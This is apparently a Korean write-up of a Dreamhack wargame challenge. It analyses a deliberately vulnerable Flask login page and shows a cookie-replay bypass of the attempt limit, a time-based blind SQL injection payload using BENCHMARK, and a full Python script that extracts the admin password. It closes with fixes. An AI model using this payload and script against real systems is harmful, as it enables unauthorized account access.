# Login Page

https://dreamhack.io/wargame/challenges/566

## 문제 분석

`admin` 계정의 비밀번호를 알아내 로그인하고 플래그를 획득하는 문제입니다.


```python
#!/usr/bin/env python3
from threading import RLock
import base64
import os

from flask import Flask, redirect, render_template, request, session
import pymysql

with open('./flag', 'r') as f:
    FLAG = f.read()

MAX_LOGIN_TRIES = 6

SQL_BAN_LIST = [
    'update', 'extract', 'lpad', 'rpad', 'insert', 'values', '~', ':', '+',
    'union', 'end', 'schema', 'table', 'drop', 'delete', 'sleep', 'substring',
    'database', 'declare', 'count', 'exists', 'collate', 'like', '!', '"',
    '$', '%', '&', '+', '.', ':', '<', '>', 'delay', 'wait', 'order', 'alter'
]

app = Flask(__name__)
app.secret_key = os.urandom(32)

def connect_mysql():
    db = pymysql.connect(host='localhost',
                         port=3306,
                         user=os.environ['MYSQL_USER'],
                         passwd=os.environ['MYSQL_PASSWORD'],
                         db='reset_db',
                         charset='utf8')
    cursor = db.cursor()
    return db, cursor

def check_query_ban_list(query):
    for banned in SQL_BAN_LIST:
        if banned in query.lower():
            return False
    return True

def reset_password():
    global cursor, db

    # Generate new password.
    while True:
        new_password = base64.b64encode(base64.b64encode(os.urandom(16))).decode()
        if check_query_ban_list(new_password):
            break

    # Update new password.
    done = False
    while not done:
        try:
            query = 'UPDATE users SET password = %s WHERE username = \'admin\''
            cursor.execute(query, (new_password, ))
            db.commit()
            done = True
        except pymysql.err.InterfaceError:
            db.close()
            db, cursor = connect_mysql()

@app.route('/', methods=['GET', 'POST'])
def index():
    if session:
        return redirect('/login')

    if request.method == 'GET':
        return render_template('index.html')

    # POST
    # Set a session per user.
    if not session:
        session['id'] = os.urandom(16)
        session['tries'] = 0
    return redirect('/login')

@app.route('/login', methods=['GET', 'POST'])
def login():
    global cursor, db

    if not session:
        return redirect('/')

    if request.method == 'GET':
        return render_template('login.html', msg=None)

    # POST
    # Try to login.
    args = request.form

    if 'username' not in args and 'password' not in args:
        return render_template('login.html', msg='Enter username and password.')

    elif 'username' not in args and 'password' in args:
        return render_template('login.html', msg='Enter username.')

    elif 'username' in args and 'password' not in args:
        return render_template('login.html', msg='Enter password.')

    username = args['username']
    password = args['password']

    if not username and not password:
        return render_template('login.html', msg='Enter username and password.')

    elif not username and password:
        return render_template('login.html', msg='Enter username.')

    elif username and not password:
        return render_template('login.html', msg='Enter password.')

    if not check_query_ban_list(username) \
            or not check_query_ban_list(password):
        reset_password()
        session['tries'] = 0
        msg = 'What? you are hacker! I reset password!'
        return render_template('login.html', msg=msg)

    # Query the user.
    done = False
    while not done:
        try:
            query = 'SELECT * FROM users WHERE username = \'{0}\' ' \
                    'AND password = \'{1}\''
            with lock:
                query = query.format(username, password)
                cursor.execute(query)
                ret = cursor.fetchone()
            done = True
        except pymysql.err.InterfaceError:
            db.close()
            db, cursor = connect_mysql()

    # Failed to login.
    if not ret:
        session['tries'] += 1
        tries = session['tries']
        remain_tries = MAX_LOGIN_TRIES - tries
        if remain_tries <= 0:
            reset_password()
            session['tries'] = 0
            msg = 'Password is reset.'
            msg = msg.format(remain_tries)
            return render_template('login.html', msg=msg)

        msg = 'Password will be reset after {0} unsuccessful login attempts.'
        msg = msg.format(remain_tries)
        return render_template('login.html', msg=msg)

    # Succeed to login but double-check.
    actual_username = ret[1]
    actual_password = ret[2]

    if username != actual_username or password != actual_password:
        reset_password()
        session['tries'] = 0
        msg = 'What? you are hacker! I reset password!'
        return render_template('login.html', msg=msg)

    # Print flag.
    return render_template('login.html', msg=FLAG)

if __name__ == '__main__':
    lock = RLock()
    db, cursor = connect_mysql()
    reset_password()
    app.run(host='0.0.0.0', port=8000)
    db.close()

```

서버는 기동 시 `reset_password()`를 호출해 `admin` 계정의 비밀번호를 무작위 32자 문자열로 초기화합니다. 로그인을 시도할 때는 다음 세 가지 방어 장치가 차례로 동작합니다.

- `check_query_ban_list()`: `username`이나 `password`에 `SQL_BAN_LIST`의 금지 키워드가 포함되면 비밀번호를 즉시 재설정합니다.
- 로그인 실패 횟수 제한: `session['tries']`가 `MAX_LOGIN_TRIES`(6회)에 도달하면 비밀번호를 새로 초기화합니다.
- 로그인 성공 후 2차 검증: SQL 쿼리가 레코드를 반환하더라도 `username != actual_username or password != actual_password`이면 해킹 시도로 간주하고 비밀번호를 초기화합니다.

단순 로그인 우회(`' OR 1=1 -- `)로는 2차 검증에 걸려 비밀번호가 바뀌므로 실제 `admin` 비밀번호 32자를 그대로 추출해 정상 로그인해야 플래그를 얻을 수 있습니다.

---

## 취약점 분석

### 1. 클라이언트 쿠키 기반 세션(`session['tries']`)의 재사용

Flask의 기본 `session` 객체는 상태 데이터를 서버 메모리가 아닌 클라이언트 브라우저 쿠키에 서명된 형태로 저장합니다. 로그인에 실패하면 서버는 `session['tries'] += 1`로 증가시킨 새 쿠키를 `Set-Cookie` 응답 헤더로 내려줍니다.

그러나 서버가 이전 쿠키를 무효화하지 않기 때문에 클라이언트가 응답의 새 쿠키를 무시하고 `tries`가 6 미만인 기존 서명 쿠키를 매 요청마다 그대로 다시 전송하면 `remain_tries <= 0` 조건에 도달하지 않습니다. 이 방식으로 6회 실패 시 비밀번호가 초기화되는 제한을 우회할 수 있습니다.

### 2. 문자열 포매팅 SQL Injection과 블랙리스트 우회

`/login` 라우트는 사용자 입력값을 파라미터 바인딩 없이 `query.format(username, password)`로 SQL 문자열에 직접 결합합니다.

```python
query = "SELECT * FROM users WHERE username = '{0}' AND password = '{1}'"
query = query.format(username, password)
```

`SQL_BAN_LIST`에는 `sleep`, `substring`, `like`, `<`, `>`, `union`, `delay`, `wait` 등이 등록되어 있지만 다음 구문과 MySQL 함수는 차단 목록에서 빠져 있습니다.

- 논리 연산자 및 주석: `||`, `OR`, `-- `
- 조건 및 문자열 추출: `IF()`, `MID()`, `ORD()`
- 연산 지연 함수: `BENCHMARK()`, `MD5()`, `NOW()`

### 3. `BENCHMARK()` 반환값(`0`)을 활용한 2차 검증 회피

이 문제에서는 Boolean 기반 Blind SQL Injection처럼 `WHERE` 절을 참으로 만들어 로그인을 성공시키면 163행의 `password != actual_password` 검사에 걸려 비밀번호가 즉시 초기화됩니다.

반면 `BENCHMARK(10000000, MD5(NOW()))` 함수는 지정된 횟수만큼 연산을 반복해 응답 시간을 지연시킨 뒤 항상 **`0`(거짓)**을 반환합니다. 따라서 `password` 파라미터에 다음 페이로드를 주입하면 조건이 참일 때만 수 초간 지연이 발생하고 쿼리 결과는 여전히 거짓(`ret = None`)으로 끝나므로, 2차 검증에 의한 비밀번호 초기화를 유발하지 않고 한 글자씩 문자를 판별할 수 있습니다.

```sql
'||IF(ORD(MID(password, 1, 1))='65', BENCHMARK(10000000, MD5(NOW())), 0) -- 
```

---

## 익스플로잇

### 1. 비밀번호 길이와 문자 집합 확인

`reset_password()`의 생성 식을 단계별로 분해하면 비밀번호의 길이는 항상 32자입니다.

```python
new_password = base64.b64encode(base64.b64encode(os.urandom(16))).decode()
```

- `os.urandom(16)`: 무작위 16바이트를 생성합니다.
- 1차 `base64.b64encode()`: Base64는 3바이트를 4문자로 인코딩하므로 16바이트가 24바이트(`==` 패딩 포함)가 됩니다.
- 2차 `base64.b64encode()`: 24바이트를 다시 인코딩하면 패딩 없이 정확히 32바이트가 됩니다.
- `.decode()`: 32바이트 데이터를 길이 32의 Python 문자열(`str`)로 변환합니다.

### 2. 익스플로잇 코드

`tries`가 6 미만인 시점의 `session` 쿠키 값을 확보해 매 요청마다 고정하고, 1번째부터 32번째 자리까지 응답 시간이 3초 이상 지연되는 문자를 찾아 비밀번호를 복원합니다.

```python
import requests
import string
import time
import sys

from requests.sessions import session

base_url = sys.argv[1]
# 로그인 실패 횟수(tries)가 6 미만인 시점에 발급받은 Flask 세션 쿠키를 고정해 재사용함
session = "eyJpZCI6eyIgYiI6InpZM2FkT0UrcHlhK3VWbVAzZWdmR1E9PSJ9LCJ0cmllcyI6M30.axuqsg.b_K6U9d4z6X6LKyAsDNa7zOiecw"

char_set = string.ascii_letters + string.digits + "+" + "/"
password = ""

with requests.Session() as s:
    for i in range(1, 33):
        for ch in char_set:
            # 이전 응답의 Set-Cookie로 tries가 증가하지 않도록 매 요청마다 초기 쿠키를 덮어씀
            s.cookies.set("session", session)
            ord_ch = ord(ch)
            data = {
                "username": "admin",
                # 일치 시 BENCHMARK로 응답을 지연시키되 반환값은 0이므로 2차 검증(비밀번호 리셋)을 회피함
                "password": f"'||IF(ORD(MID(password,{i},1))='{ord_ch}',BENCHMARK(10000000,MD5(NOW())),0) -- "
            }
            start_time = time.time()
            resp = s.post(base_url + "/login", data=data)
            end_time = time.time()

            if end_time - start_time > 3:
                password += ch
                print(f"{i}: Found character: {ch}, current password: {password}")
                break

print(f"Final password: {password}")
```

스크립트 실행이 끝나면 출력된 32자리 `Final password`와 `admin` 아이디로 `/login`에 정상 로그인하여 플래그를 획득합니다.

---

## 결론

이 문제는 SQL 문자열 직접 결합, 블랙리스트 필터링의 한계, 클라이언트 쿠키에 의존한 시도 횟수 제한이 겹칠 때 Time-Based Blind SQL Injection으로 이어지는 과정을 다룹니다.

이를 방지하기 위한 대응 방안은 다음과 같습니다.

1. **파라미터 바인딩(Prepared Statement) 적용**: `reset_password()`에서 `cursor.execute(query, (new_password,))`를 사용한 것처럼 `/login`의 `SELECT` 쿼리에도 플레이스홀더(`%s`)와 파라미터 튜플을 전달해 쿼리 구조 변조를 차단해야 합니다.
2. **서버 측 시도 횟수 관리**: 로그인 실패 횟수(`tries`) 같은 보안 상태 값은 클라이언트가 이전 값을 재전송할 수 있는 쿠키에 두지 않고 Redis나 데이터베이스 등 서버 측 저장소에서 계정·IP 단위로 관리해야 합니다.